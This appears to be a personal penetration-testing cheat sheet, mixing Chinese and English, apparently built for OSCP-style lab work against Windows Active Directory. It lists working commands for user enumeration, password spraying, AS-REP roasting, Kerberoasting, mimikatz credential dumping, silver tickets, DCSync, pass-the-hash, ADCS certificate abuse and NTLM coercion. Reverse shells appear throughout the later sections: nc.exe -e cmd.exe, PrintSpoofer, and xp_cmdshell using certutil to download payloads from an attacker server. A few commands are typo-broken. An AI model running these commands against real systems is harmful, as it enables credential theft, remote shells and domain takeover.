# Ctrl+Z 后恢复终端
stty raw -echo; fg; reset
stty columns 200 rows 200
```

### Port Knocking

```bash
cat /etc/knockd.conf
knock "$IP" 7469 8475 9842
```

### Nikto

```bash
nikto -h "http://$IP:80"
nikto -h "https://$IP:80" -ssl
```

# 目标有多个 HTTP 端口时，可逐个指定端口检查已知漏洞与配置问题。

### Linux 文件与凭据搜索

```bash
find / -type f 2>/dev/null -exec grep -lE 'password|passwd|secret|token|api[_-]key|credential' {} \\\\\;
find / -type f \\( -name '*.conf' -o -name '*.cfg' -o -name '*.ini' -o -name '.env' -o -name '*.sql' -o -name '*.bak' -o -name '*.old' -o -name '*.backup' -o -name '*.php' \\) 2>/dev/null
find / -path '*/.ssh/*' -type f 2>/dev/null
```

### Base64

```bash
echo -n 'text' | base64
echo 'b64str' | base64 -d
```

### Host Discovery

```bash
fping -aqg 192.168.249.0/24
nmap -F -v -iL ips
```

# `fping` 可生成存活主机列表，保存为 `ips` 后用于后续扫描。

### Windows MySQL Client

```cmd
.\\mysql.exe -u root -e "show databases;"
```

### PowerShell 脚本执行

```cmd
powershell -ep bypass -f C:\\Users\\security\\Desktop\\rev.ps1
```

### Kali ICMP 检查

```bash
tcpdump -i tun0 icmp
```

### Incognito Token

```text
load incognito
list_tokens -g
impersonate_token "BUILTIN\\Administrators"
```

### MSSQL 与 Impacket

```bash
impacket-mssqlclient "$USER:$PASS@$IP"
```


---

## 06. Active Directory

IP=
USER=
PASS=
DOMAIN=

### 03. DOMAIN / DC ENUMERATION!

whoami
whoami /upn
whoami /fqdn
net user /domain                   # users under the same domain
net group /domain
net group "Domain Admins" /domain

#PowerView.ps1
Get-NetDomain
Get-NetDomainController 别名 Get-NetDomainTrust
Get-NetUser
Get-NetUser | select cn
Get-NetUser | select cn,pwdlastset,lastlogon
Get-NetGroup | select cn
Get-NetGroup "Sales Department" | select member
Get-DomainTrust
Get-DomainTrustMapping
Get-NetComputer
Get-NetComputer | select operatingsystem,dnshostname
Get-NetComputer | select dnshostname,operatingsystem,operatingsystemversion
Find-LocalAdminAccess
Get-NetSession -ComputerName files04
Get-NetSession -ComputerName web04
Get-NetSession -ComputerName files04 -Verbose
Get-NetSession -ComputerName web04 -Verbose
Get-NetSession -ComputerName client74

### 04. SMB! / RPC ENUMERATION! share!     这里对一个目标 和多个目标 都是同意的parameters

nxc smb $IP -u '' -p '' --shares  # 2. 匿名枚举 SMB 共享
nxc smb $IP -u "$USER" -p "$PASS"  # 3. 验证账号密码
nxc smb $IP -u "$USER" -p "$PASS" --shares  # 4. 使用凭据枚举 SMB 共享
nxc smb $SUBNET -u "$USER" -p "$PASS"  # 5. 使用凭据扫描整个网段（横向移动）
nxc smb $SUBNET -u "$USER" -p "$PASS" --local-auth  # 6. 使用本地账号认证扫描整个网段（横向移动）
nxc smb $IP -d "$DOMAIN" -u "$USER" -p "$PASS" --shares  # 7. 使用域账号认证并枚举共享


!!!user     # null uesrs
nxc smb $IP -u '' -p '' --users         # null emulate      有适合smb不行，改成ldap就可以了 命令在下面
nxc smb $IP -u 'guest' -p ''            # Guest账号（RID 501）
nxc smb 10.112.149.68 -u 'guest' -p '' --generate-hosts-file hosts   # **拿到主机名 + 域名，自动生成 hosts 格式文件**，输出到本地 `hosts` 文件
nxc smb $IP --rid-brute
impacket-lookupsid anonymous@$IP -no-pass     # RID Cycling：Impacket

rpcclient -U "" -N $IP                        
# 成功以后的交互命令
	enumdomusers  
	enumdomgroups  
	querydispinfo
# 提取用户名（密码喷洒用） 
	grep -oP 'user:\[\K[^\]]+' users.txt > userlist.txt 
# 提取组名 
	grep -oP 'group:\[\K[^\]]+' groups.txt > grouplist.txt

以下是一键自动
enum4linux-ng -A $IP                          # 综合 SMB/RPC 枚举  smb 混合多个端口提供的服务
    enum4linux-ng -u 'M.Mason' -p 'Password123' $IP


nxc smb $IP -d $DOMAIN -u $USER -p $PASS --users  # 枚举域用户
| grep -oP '^\s*SMB\s+.*?\s{2,}\K[A-Za-z][A-Za-z0-9._-]*(?=\s{2,}(?:\d{4}-\d{2}-\d{2}|<never>))' | tee users.txt

nxc smb $IP -u 'guest' -p '' --rid-brute    # 使用 Guest 空密码尝试通过 RID 枚举用户和组
nxc smb $IP -u 'guest' -p '' --rid-brute | grep -oP '(?<=\\)[^ ]+(?= \(SidTypeUser\))' | sort -u | tee users.txt


smbmap -H $IP                       smbmap：**侦察工具 → 看共享 + 权限**        最可能成功  
smbmap -H $IP -r
smbmap -H $IP -u $USER -p "$PASS"
smbmap -H $IP -u $USER -p "$PASS" -r $SHARE

smbclient -L //$IP -N                          # （交互式，类似 ftp）                        
smbclient -L //$IP -U "$USER"
mbclient -L //$IP -U "$USER%$PASS"

smbclient //$IP/$SHARE -U "$USER"              #  交互不能发带 -L 
smbclient //$IP/$SHARE -U "$USER%$PASS" 
smbclient //$IP/$SHARE -U "$USER" -c 'recurse ON;prompt OFF;mget *'
share名称有空格 用引号
smbclient '//192.168.169.175/Password Audit' -U 'resourced.local\V.Ventz'

impacket-smbclient "$DOMAIN/$USER:$PASS@$IP"   #  这个更强，交互性更强     use $FIle   cd xxx 
shares 
use Password Audit
ls
get

rpcclient -U "" -N $IP
rpcclient -U "$USER" $IP


impacket-rpcdump $IP  前置:TCP 135 端口开放
impacket-rpcdump domain/user:pass@$IP -port 445 备选：也可以走 SMB 管道（445/139）
enum4linux -a 10.10.10.10  利用空会话 (null session)   #已经基本不再维护
enum4linux-ng 10.10.10.x        #new    等于 整合  nmblookup, smbclient -L, rpcclient, net rpc  全部
 
RECURSE ON;                                       #  RECURSE ON;PROMPT OFF;mget *
PROMPT OFF;
mget *

smbclient  # 交互最强   flag 大写
smbmap       #查权限最强 flag 小写

nxc smb --shares    

gpp-decrypt                    #cpassword


### 05. DOMAIN USERS & GROUPS!

net user /domain
net user $USER /domain
net group /domain
net group "$GROUP" /domain
Get-NetUser
Get-NetUser | select cn,pwdlastset,lastlogon
Get-NetGroup
Get-NetGroup "$GROUP" | select member
Get-NetComputer
Get-NetComputer | select dnshostname,operatingsystem
Find-DomainUserLocation

### 06. LDAP ENUMERATION!

nxc ldap $IP -d $DOMAIN -u $USER -p $PASS                  # 检查 LDAP 认证是否成功
nxc ldap $IP -d $DOMAIN -u $USER -p $PASS --users          # 枚举域用户
nxc ldap $IP --users
 nxc ldap "$IP" --users | grep -oP 'LDAP\s+\S+\s+389\s+\S+\s+\K[A-Za-z]+(?:\.[A-Za-z]+)?(?=\s{2,})' | tee users.txt  # 枚举域用户 spray password
nxc ldap $IP -d $DOMAIN -u $USER -p $PASS --groups         # 枚举域组
nxc ldap $IP --groups "具体组"                                 # 枚举具体组的用户
nxc ldap $IP -d $DOMAIN -u $USER -p $PASS --computers      # 枚举域计算机  
nxc ldap $IP -d $DOMAIN -u $USER -p $PASS --users --groups # 同时枚举用户和组（确认版本支持）

nxc ldap $IP -u '' -p '' --users       # 尝试匿名枚举 LDAP 用户
nxc ldap $IP -u '' -p '' --groups      # 尝试匿名枚举 LDAP 组

nxc ldap $IP -d $DOMAIN -u $USER -p $PASS --bloodhound -c All  # 收集 BloodHound 所需的 AD 数据     我没有装对应的python 我有别的了，不想再调试，怕弄坏
nxc ldap 192.168.244.97 -u 'charlotte' -p 'Game2On4.!' --dns-server 192.168.244.97 --bloodhound --collection All

bloodyad --host $IP -d $DOMAIN -u $USER -p $PASS get object 用户名 --attr memberOf  # 查询 用户名 所属的组
bloodyad --host $IP -d $DOMAIN -u $USER -p $PASS get object 用户名 --attr sAMAccountName  # 查询用户登录名
bloodyad --host $IP -d $DOMAIN -u $USER -p $PASS get object 用户名 --attr description  # 查询用户描述
bloodyad --host $IP -d $DOMAIN -u $USER -p $PASS get object 用户名 --attr servicePrincipalName  # 查询 SPN 属性

bloodyad --host "$IP" -d "$DOMAIN" -u "$USER" -p "$PASS" add groupMember "目标组名" "目标用户名"

BASE="DC=cascade,DC=local"
ldapsearch -x -H ldap://$IP -b "$BASE" "(objectClass=*)" sAMAccountName userPrincipalName description
ldapsearch -x -H ldap://$IP -b "$BASE" '(objectCategory=person)' sAMAccountName                                        #枚举用户
ldapsearch -x -H ldap://$IP -b "$BASE" '(&(objectCategory=person)(objectClass=user))' sAMAccountName description       #枚举用户及描述
ldapsearch -x -H ldap://$IP -b "$BASE" "(sAMAccountName=$USER)"					# 查询域信息,（指定属性可以他出来的东西自己加上去）
ldapsearch -x -H ldap://$IP -b "$BASE"                                                          # 这个最完整要什么自己加上去

windapsearch
**封装好的 LDAP 查询工具，替代手写长长的 ldapsearch 命令，专门用来查 AD 域的用户、计算机、组、属性**...

windapsearch --dc "$IP" -m users                         # 枚举域用户
windapsearch --dc "$IP" -m users --full                  # 枚举用户并显示所有可读取属性
windapsearch --dc "$IP" -m users -o users.txt            # 枚举用户并保存结果
windapsearch --dc "$IP" -m users --full -j -o users.json # 将完整用户枚举结果保存为 JSON

### 07. KERBEROS USER ENUMERATION!     #Kerbrute 就是一个利用 Kerberos 协议进行枚举和认证测试的工具

kerbrute userenum -d $DOMAIN --dc $IP $WORDLIST                        #枚举有效用户名
kerbrute userenum -d $DOMAIN --dc $IP $WORDLIST | tee valid-users.txt

kerbrute passwordspray -d $DOMAIN --dc $IP $WORDLIST "$PASS"           # 密码喷洒
kerbrute passwordspray -d $DOMAIN --dc $IP $WORDLIST "$PASS" -o spray-results.txt
kerbrute bruteforce -d $DOMAIN --dc $IP combos.txt                     #  里面是这种格式的  alice:Password123

### 08. AD CREDENTIAL DISCOVERY!

Find-DomainShare
Find-InterestingDomainShareFile
nxc smb $SUBNET -u $USER -p "$PASS" --shares
smbmap -H $IP -u $USER -p "$PASS" -r $SHARE
Get-NetSession -ComputerName $IP
Find-DomainUserLocation


### 09. AS-REP ROASTING!               #破解用户密码   不一定需要域账号

impacket-GetNPUsers $DOMAIN/ -usersfile valid-users.txt -dc-ip $IP -no-pass
impacket-GetNPUsers $DOMAIN/$USER -dc-ip $IP -no-pass
impacket-GetNPUsers $DOMAIN/$USER:$PASS -dc-ip $IP 
impacket-GetNPUsers $DOMAIN/$USER:$PASS -dc-ip $IP > asrep.txt
impacket-GetNPUsers $DOMAIN/ -usersfile valid-users.txt -dc-ip $IP -no-pass > asrep.txt

！！！ 以上只是查询 as-rep 的用户， 以下才是重点

impacket-GetNPUsers  $DOMAIN/$USER:$PASS -dc-ip $IP -request -format john -outputfile asrep_hash.txt





impacket-GetNPUsers $DOMAIN/ -dc-ip $IP                   #寻找 AS-REP vulnerable users
impacket-GetNPUsers -dc-ip $IP -request -outputfile hashes.asreproast $DOMAIN/$USER           #已经有一个域账号时
impacket-GetNPUsers $DOMAIN/ -dc-ip <DC_IP>
sudo hashcat -m 18200 hashes.asreproast /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule --force

.\Rubeus.exe asreproast
.\Rubeus.exe asreproast /nowrap                 #它会自动寻找：  DONT_REQUIRE_PREAUTH
hashcat -m 18200 asrep.txt $WORDLIST            #AS-REP → 18200


### 10. KERBEROASTING!                  #攻击对象：拥有 SPN 的域用户 Service Account

impacket-GetUserSPNs $DOMAIN/$USER:"$PASS" -dc-ip $IP
impacket-GetUserSPNs $DOMAIN/$USER:"$PASS" -dc-ip $IP -request
impacket-GetUserSPNs $DOMAIN/$USER:"$PASS" -dc-ip $IP -request -outputfile kerb.txt
impacket-GetUserSPNs $DOMAIN/$USER:"$PASS" -dc-ip $IP -request > kerberoast.txt    得到：$krb5tgs$23$...

nxc ldap $DOMAIN -u $USER -p $PASS --kerberoast kerb.txt

impacket-secretsdump htb/john@10.129.69.159
impacket-secretsdump $DOMAIN/$USER@$IP


Get-NetUser -SPN         #查询域内所有绑定了 `ServicePrincipalName (SPN)` 的域用户账号
impacket-GetNPUsers htb.local/ -dc-ip 10.129.69.159 -usersfile users.txt -no-pass

.\Rubeus.exe kerberoast
.\Rubeus.exe kerberoast /outfile:hashes.kerberoast
hashcat -m 13100 kerberoast.txt $WORDLIST                    #TGS-REP → 13100


#### Silver Ticket!      #访问目标服务
need:
1. SPN password hash
2. Domain SID
3. Target SPN

mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" "lsadump::sam" "lsadump::secrets" "exit"
mimikatz.exe "privilege::debug" "token::elevate"  "sekurlsa::logonpasswords" "lsadump::sam" "lsadump::secrets" "exit"

mimikatz # privilege::debug
mimikatz # token::elevate
mimikatz # sekurlsa::logonpasswords
mimikatz # lsadump::sam
mimikatz # lsadump::sam /system:C:\Windows.old\Windows\System32\SYSTEM /sam:C:\Windows.old\Windows\System32\SAM  #翻具体的老文件

### `lsadump::sam /system:xxx /sam:xxx`（离线文件版）               OSCP 最常用手搓替代：impacket secretsdump.py
- 目标：**你指定的 SAM + SYSTEM 两个 hive 文件**（你这里是 Windows.old 里的旧备份


Get-DomainSID
nxc ldap $IP -u lowuser -p 'password' -d corp.com --get-sid
whoami /user          #去掉最后的 RID   S-1-5-21-1987370270-658905905-1781884369-1105 -> S-1-5-21-1987370270-658905905-1781884369
   Forge Silver Ticket
  mimikatz # kerberos::golden /sid:<DOMAIN_SID> /domain:$DOMAIN/ptt /target:<TARGET> /service:<SERVICE> /rc4:<SPN_NTLM_HASH> /user:$USER
  klist          #检查票据  
  应该看到：
  Client: jeffadmin
  Server: http/web04.corp.com
  然后
iwr -UseDefaultCredentials http://web04



mimikatz # lsadump::dcsync /user:$DOMAIN\$USER              得到：                Hash NTLM: <HASH>  拥有 DCSync 权限
类似的命令 ：
	mimikatz # lsadump::dcsync /user:corp\Administrator
        impacket-secretsdump -just-dc "$DOMAIN/$USER:$PASS@$IP"                     # 执行 DCSync，提取域内凭据 Hash

hashcat -m 1000 hashes.dcsync /usr/share/wordlists/rockyou.txt             #1000 = NTLM


### 11. PASSWORD SPRAYING!

nxc smb "$IP"  -u users.txt -p users.txt --continue-on-success
nxc smb $SUBNET -u $USER -p "$PASS"
nxc smb $SUBNET -u users.txt -p "$PASS"
nxc smb $SUBNET -u users.txt -p passwords.txt --no-bruteforce
nxc smb $IP -u $USER -p "$PASS"
                                                                           #-d OSCP --no-bruteforce --continue-on-success
nxc smb "$IP"  -u users.txt -H ntlm.txt --continue-on-success              # H 可以接文件和 单个hash  
nxc smb targets.txt -u users.txt -H ntlm.txt --continue-on-success


### 12. CREDENTIAL VALIDATION!

nxc smb $IP -u $USER -p "$PASS"
nxc smb $SUBNET -u $USER -p "$PASS"
nxc winrm $IP -u $USER -p "$PASS"      # 10.10.10.0/24
nxc rdp $IP -u $USER -p "$PASS"
nxc ldap $IP -u $USER -p "$PASS"


### 13. HOST ACCESS!

wmic /node:$IP /user:$USER /password:$PASS process call create "cmd.exe"         #wmic       远程打开进程，可以cmd，powershell，等
winrs -r:$HOST -u:$USER -p:$PASS "cmd /c hostname"                               #Windows 自带工具, 一般用一下的工具
evil-winrm -i $IP -u $USER -p "$PASS"
evil-winrm -i $IP -u $USER -p "$PASS" -S              # S = 启用SSL
evil-winrm -i $IP -u $USER -H $NTLM

	PsExec! (Local Administrator)           #通过 SMB 访问目标`ADMIN$`共享，上传`psexesvc.exe`，远程创建 Windows 服务并启动，服务执行指令，获取远程 Shel
	                                        #需要TCP 445开放，ADMIN$可访问，开启文件和打印机共享，目标账户具备本地管理员权限。 
.\PsExec64.exe \\$HOST -u $DOMAIN\$USER -p $PASS cmd
xfreerdp /v:$IP /u:$USER /p:"$PASS" /cert:ignore /dynamic-resolution +clipboard
xfreerdp /v:$IP /u:$USER /p:"$PASS" /cert:ignore /dynamic-resolution +clipboard /sec:nla
xfreerdp /v:$IP /u:$USER /p:"$PASS" /cert:ignore /dynamic-resolution +clipboard /sec:tls
xfreerdp /v:$IP /u:$USER /p:"$PASS" /d:$DOMAIN /cert:ignore /dynamic-resolution +clipboard


! Overpass-the-Hash!

	# Mimikatz
	sekurlsa::pth /user:$USER /domain:$DOMAIN /ntlm:$NTLM /run:powershell
	# 查看 Kerberos Ticket
	klist
	# 触发 Kerberos 认证
	net use \\$HOST
	# 再次查看
	klist

! Pass-the-Ticket!             #核心: TGT/TGS → .kirbi → kerberos::ptt → klist → Access

	# Mimikatz
	privilege::debug
	# 导出 Ticket
	sekurlsa::tickets /export
	# 注入 Ticket
	kerberos::ptt $TICKET.kirbi
	# 查看 Ticket
	klist


拿到 Credential 后要做什么？!!

nxc smb $IP -d $DOMAIN-u $USER -p $PASS
smbmap -H $IP -d $DOMAIN-u $USER -p $PASS
smbclient //$IP/<SHARE> -U '$DOMAIN\$USER'
evil-winrm -i $IP -u $USER -p $PASS
impacket-GetUserSPNs $DOMAIN/$USER -dc-ip $IP                              #检查 Kerberos 攻击机会
impacket-GetUserSPNs $DOMAIN/$USER -dc-ip $IP -request  > kerberoast1.txt 
impacket-GetNPUsers $DOMAIN/ -dc-ip $IP -usersfile users.txt -no-pass       #检查 AS-REP Roasting
nxc ldap $IP-d $DOMAIN -u $USER -p $PASS                         #检查 LDAP  目的： 获取更多域信息，发现其他攻击路径。
rpcclient -U '$DOMAIN/$USER%<PASSWORD>' $IP                            #检查 RPC  目的： 获取更多域信息，发现其他攻击路径

!!!拿到admin credentials的 拿flag 方式
smbclient "//$IP/C$" -U "$DOMAIN/$USER"                  # 445  SMB 交互式文件管理，浏览/下载/上传文件
impacket-psexec "$DOMAIN/$USER:$PASS@$IP"               #  445  SMB 远程执行，获取 Windows 命令 Shell                      好用
impacket-psexec "$USER:$PASS@$IP" 
impacket-psexec -hashes "$HASH" "$DOMAIN/$USER@$IP"
impacket-wmiexec "$DOMAIN/$USER:$PASS@$IP"              #  135  WMI/DCOM 远程执行，获取 Windows 命令 Shell
evil-winrm -i "$IP" -u "$USER" -p "$PASS"                # 5985/5986 WinRM 远程连接，获取交互式 PowerShell Shell               好用



0. 拿到credential 要枚举的权限!!!

nxc smb $IP -d $DOMAIN -u $USER -p $PASS                  # 检查 SMB 认证及相关主机信息
nxc winrm $IP -d $DOMAIN -u $USER -p $PASS                # 检查 WinRM 认证及远程管理访问能力
nxc ldap $IP -d $DOMAIN -u $USER -p $PASS                 # 检查 LDAP 认证
nxc rdp $IP -d $DOMAIN -u $USER -p $PASS                  # 检查 RDP 认证
nxc ssh $IP -u $USER -p $PASS                             # 检查 SSH 认证（不指定域）




### 14. LOCAL ADMIN / REMOTE ACCESS!

Find-LocalAdminAccess
nxc smb $SUBNET -u $USER -p "$PASS"
nxc smb $SUBNET -u $USER -p "$PASS" --shares

### 15. COMPROMISED HOST ENUMERATION!

whoami
whoami /user
whoami /groups
whoami /priv
hostname
systeminfo
ipconfig /all
route print
netstat -ano
net user
net localgroup
net localgroup administrators
Get-LocalUser
Get-LocalGroup
Get-LocalGroupMember Administrators
Get-Process
Get-CimInstance Win32_Process | Select-Object Name,ProcessId,ExecutablePath
Get-Service
Get-CimInstance Win32_Service
Get-CimInstance -ClassName win32_service | Select Name,StartName,State,PathName



### 16. CREDENTIAL & SECRET HARVESTING!

Get-ChildItem C:\Users -Force
Get-ChildItem C:\ProgramData -Force
Get-ChildItem C:\ -Include *.txt,*.ini,*.xml,*.config,*.kdbx -File -Recurse -ErrorAction SilentlyContinue
Get-ChildItem C:\ -Include *.bak,*.old,*.backup,*.zip,*.7z,*.rar -File -Recurse -ErrorAction SilentlyContinue
(Get-PSReadlineOption).HistorySavePath
type C:\Users\$USER\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
cmdkey /list
Get-ChildItem C:\ -File -Recurse -ErrorAction SilentlyContinue | Select-String -Pattern 'password|passwd|pwd|secret|token|apikey|api_key'

cmd command   type %userprofile%\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt


### 17. GPP / GROUPS.XML!

net use z: \\$IP\SYSVOL
dir /s Groups.xml
type Groups.xml
gpp-decrypt <CPASSWORD>

CHECK:
Groups.xml and the cpassword attribute.

MEANING:
Legacy Group Policy Preferences can expose encrypted credentials in Groups.xml; gpp-decrypt recovers the plaintext when a vulnerable cpassword is present.

NEXT:
Recovered password → Credential Validation.

### 18. KERBEROS TICKETS!

klist
.\Rubeus.exe triage
.\Rubeus.exe dump
.\Rubeus.exe purge
.\Rubeus.exe asktgt /user:$USER /password:$PASS /ptt
.\Rubeus.exe ptt /ticket:ticket.kirbi
Rubeus.exe kerberoast
Rubeus.exe asreproast
hashcat --example-hashes  | grep -i kerberos -C 10


### 19. NTLM / HASHES!

hashcat -m 1000 $FILE $WORDLIST
impacket-secretsdump $DOMAIN/$USER:"$PASS"@$IP -just-dc    #**远程提取（已获得管理员权限**
impacket-secretsdump -hashes :NTLM DOMAIN/USER@$IP           # 远程提取  用hash

impacket-secretsdump -sam SAM -system SYSTEM LOCAL        #**提取本地**
impacket-secretsdump -ntds ntds.dit -system SYSTEM LOCAL     #**提取域**



### 20. PASS-THE-HASH!

psexec.py $DOMAIN/$USER@$IP -hashes <LMHASH>:<NTHASH>
smbexec.py $DOMAIN/$USER@$IP -hashes <LMHASH>:<NTHASH>
wmiexec.py $DOMAIN/$USER@$IP -hashes <LMHASH>:<NTHASH>
evil-winrm -i $IP -u $USER -H <NTHASH>

CHECK:
Whether the target accepts NTLM authentication using the hash.

MEANING:
The password itself is not required when the protocol/application accepts the NT hash for authentication.

NEXT:
Successful PtH → Host Access / Lateral Movement.

### 21. LATERAL MOVEMENT!

nxc smb ips       
nxc winrm ips        #dump hostname and windows version,  domain controller
nxc smb ips -u $USER -p "$PASS"
nxc smb ips -u $USER -p "$PASS" --shares
nxc smb ips -u $USER -p "$PASS" --users
nxc smb ips -u $USER -p "$PASS" --users | fgrep -v '[' | fgrep -vi 'username' | awk '{print $5}' | tee users.txt    #!!!
nxc smb ips -u $USER -p "$PASS" --rid-brute   #拿到用户名清单,拿到用户名清单
nxc winrm $SUBNET -u $USER -p "$PASS"
nxc rdp $SUBNET -u $USER -p "$PASS"
nxc smb $SUBNET -u $USER -H <NTHASH>
Find-LocalAdminAccess
Get-NetSession -ComputerName $IP
Find-DomainUserLocation

### 22. BLOODHOUND!

sudo bloodhound-python -u "$USER" -p "$PASS" -ns $IP -d $DOMAIN -c all       #这个好像已经被我搞坏了                # 另一种方法 用 impacket ldap 的也可以

一下这个可以
nxc ldap 10.1.197.113 -u jack.dowland -p musicman1 -d SYSCO.LOCAL --bloodhound --collection all --dns-server 10.1.197.113
nxc ldap $IP -u $USER -p $PASS -d $DOMAIN --bloodhound --collection all --dns-server $IP


.\SharpHound.exe -c All
.\SharpHound.exe -c Default

bloodhound-python \
-u 'Eric.Wallows' \
-p 'EricLikesRunning800' \
-d 'oscp.exam' \
-ns 10.10.113.146 \
-dc 'DC01.oscp.exam' \                                                            # -dc 通常可以省略
-c All


### 23. ACL ABUSE!

Get-ObjectAcl -Identity $USER
Get-DomainObjectAcl -Identity $USER
Get-DomainObjectAcl -Identity "$TARGET"
Get-ObjectAcl -Identity "$TARGET"


### 24. GPO ABUSE!

Get-DomainGPO
Get-DomainGPO -ComputerIdentity $TARGET
Get-DomainGPOLocalGroup
Get-DomainGPOUserLocalGroupMapping
Get-DomainGPOComputerLocalGroupMapping


### 25. DELEGATION!

Get-DomainComputer -TrustedToAuth
Get-DomainComputer -Unconstrained
Get-DomainUser -TrustedToAuth
Get-DomainUser -AllowDelegation
Get-DomainComputer | select dnshostname,msds-allowedtodelegateto


### 26. ADCS!

certipy-ad find -u "$USER@$DOMAIN" -p "$PASS" -dc-ip $IP
certipy-ad find -u "$USER@$DOMAIN" -p "$PASS" -dc-ip $IP -vulnerable
certipy-ad find -u "$USER@$DOMAIN" -p "$PASS" -dc-ip $IP -vulnerable -stdout   ## 实用

# 请求证书 
certipy-ad req -u 'svc_ca@WELCOME.local' -p 'newP@ssword2022' -dc-ip '10.0.30.53' -target 'DC01.WELCOME.LOCAL' -ca 'WELCOME-CA' -template 'Welcome-Template' -upn 'administrator@WELCOME.local' -sid 'S-1-5-21-141921413-1529318470-1830575104-500'

certipy-ad req -u "$ENROLL_USER" -p "$ENROLL_PASS" -dc-ip "$DC_IP" -target "$TARGET_HOST" -ca "$CA_NAME" -template "$TEMPLATE_NAME" -upn "$TARGET_UPN" -sid "$TARGET_SID"

# 证书认证拿 TGT 
certipy-ad auth -pfx administrator.pfx -dc-ip "$IP"


### 27. DOMAIN CONTROLLER / NTDS!

secretsdump.py $DOMAIN/$USER:"$PASS"@$IP -just-dc


### 28. DOMAIN PRIVILEGE ESCALATION!

BLOODHOUND:
Current User → shortest path → privileged group/account → DC


### 29. AD ENDGAME!

nxc smb $IP -u $USER -p "$PASS"
nxc smb $IP -u $USER -H <NTHASH>
evil-winrm -i $IP -u $USER -p "$PASS"
secretsdump.py $DOMAIN/$USER:"$PASS"@$IP -just-dc

### 30. AD QUICK CHECK!

AD seen → identify $DOMAIN/$IP → SMB/RPC → users/groups → LDAP/Kerberos → credentials/roasting → validate credentials → host access → local/admin enumeration → lateral movement → BloodHound/ACL/GPO/delegation/ADCS → DC/NTDS → objective

### 31. AD GREP!

grep -iE 'domain|dc|user|group|admin|ldap|kerberos|spn|asrep|tgs|ntlm|hash|password|credential|sysvol|netlogon|gpo|acl|delegation|adcs|session|local.?admin' ad.txt

31. crackmapexec!      在外面
crackmapexec smb 192.168.50.75 -u users.txt -p 'Nexus123!' -d corp.com --continue-on-success
crackmapexec smb 192.168.50.75 -u dave -p 'Flowers1' -d corp.com

32. kerbrute!      在里面
.\kerbrute_windows_amd64.exe passwordspray -d corp.com .\usernames.txt "Nexus123!"

upload!

upload ./tools/mimikatz.exe
upload ./tools/agent.exe
upload ./tools/nc.exe
upload ./tools/PrintSpoofer64.exe
upload ./tools/SharpHound.exe
upload ./tools/winPEASx64.exe
upload ./tools/SharpHound.ps1

#### SeImpersonate!

nc.exe -nv  192.168.45.229 4444  -e cmd.exe              #
nc.exe -nv  -e cmd.exe  192.168.45.229 4444  

powershell -ep bypass
.\PrintSpoofer64.exe -i -c 'C:\Users\eric.wallows\Documents\nc.exe 192.168.45.241 4444 -e cmd.exe'
xp_cmdshell "C:\Users\Public\PrintSpoofer64.exe -c C:\Users\Public\nc.exe 10.10.237.147 4444 -e cmd.exe"
PrintSpoofer64.exe -i -c cmd.exe

### SeBackupPrivilege! (上面那个比较管用)

情境一： reg save（本地 SAM / LSA，工作站常用）

reg save HKLM\SAM SAM
reg save HKLM\SYSTEM  SYSTEM
reg save HKLM\SECURITY C:\temp\SECURITY.hive

secretsdump.py -sam SAM.hive -system SYSTEM.hive -security SECURITY.hive LOCAL 

pypykatz registry --sam SAM.hive SYSTEM.hive

情景二： diskshadow + robocopy /B（DC 拿 ntds.dit）

遇到习题再补充



#### History!



00responder!

使用之前 做一些 清理 

# 先找 responder 进程并杀掉
pkill -f responder
# 保险：直接释放关键端口
sudo fuser -k 445/tcp 139/tcp 80/tcp
# 关掉 samba 服务（kali 自带 smbd 会抢 445）
sudo systemctl stop smbd nmbd

一键 
pkill -f responder; sudo systemctl stop smbd nmbd; sudo fuser -k 445/tcp 139/tcp 80/tcp; sudo rm -f /usr/share/responder/logs/*; sudo ss -ltnp | grep -E ':(445|139|80)'


sudo responder -I tun0 -v 
方法一

ntlm_theft.py --generate all --server $KALI --filename anyname


优先顺序（OSCP 靶场习惯，BROWSE 触发 > 打开触发）：

1. **`anyname.lnk`（首选）**：Explorer 进入目录渲染就触发，不需要双击，最稳。
2. **`anyname-(icon).url`（次选）**：同样浏览目录时图标加载触发，很可靠。
3. **`anyname.library-ms`**：也是浏览触发，备选，部分环境拦截。

在windows里面触发：
\\10.1.219.178\File-Share

如果进不去windows，就用方法二
coercer coerce -t 10.1.219.178 -l 10.200.148.210 -u h.potch -p 'NewPass123!' -d BUILDINGMAGIC.LOCAL
coercer coerce -t $IP -l $KALI -u $USER -p $PASS -d $DOMAIN

方法三 

nxc smb $IP -u "$USER" -p "$PASS" -d $DOMAIN -M slinky -o SERVER=$ATTACKER NAME=@Q4_report
nxc smb $IP -u "$USER" -p "$PASS" -d $DOMAIN -M slinky -o SERVER=$KALI NAME=anyname
nxc smb $IP -u "$USER" -p "$PASS" -d $DOMAIN -M slinky -o SERVER=$ATTACKER NAME=@Q4_report




time! 
sudo ntpdate "$IP"                     # date -u         sudo ntpdate -q "$IP"

impacket-GetUserSPNs "$DOMAIN/$USER:$PASS" \             ##这个做法不一定对
  -dc-ip "$IP" \
  -request-user winrm_svc
  
 !impacket-mssqlclient               #先链接 后面传nc.exe 拿reverse shell


impacket-mssqlclient "$USER:$PASS@$IP"
impacket-mssqlclient $DOMAIN/"$USER:$PASS@$IP"                 # 不加参数      SQL Server 内部配置的登录账户
impacket-mssqlclient $DOMAIN/"$USER:$PASS@$IP" -windows-auth   # Windows 本地账户或域账户      !!
 
 enable_xp_cmdshell                                            #重要   没输入一个命令都要穿插一句这个命令
 xp_cmdshell whoami
 EXEC xp_cmdshell 'certutil -urlcache -split -f http://10.10.14.9:4000/nc.exe C:\Users\sql_svc\Desktop\nc.exe';   
 EXEC xp_cmdshell 'C:\Users\sql_svc\Desktop\nc.exe -e cmd.exe 10.10.14.9 4455';                                 
 EXEC master..xp_dirtree 'C:\inetpub\wwwroot', 1, 1;  # -- 检查 Web 根目录
 EXEC MASTER.sys.xp_dirtree '\\$IP\test', 1, 1     # 先开 responder  然后回头访问触发                        
 xp_dirtree 是 SQL Server 的扩展存储过程,可以列出指定目录下的文件和子目录。

一下是成功案例
上传 PrintSpoofer
```
EXEC xp_cmdshell 'certutil -urlcache -split -f http://KALI_IP:8000/PrintSpoofer64.exe C:\Users\Public\PrintSpoofer.exe';
上传nc
```
EXEC xp_cmdshell 'certutil -urlcache -split -f http://KALI_IP:8000/nc.exe C:\Users\Public\nc.exe';
```
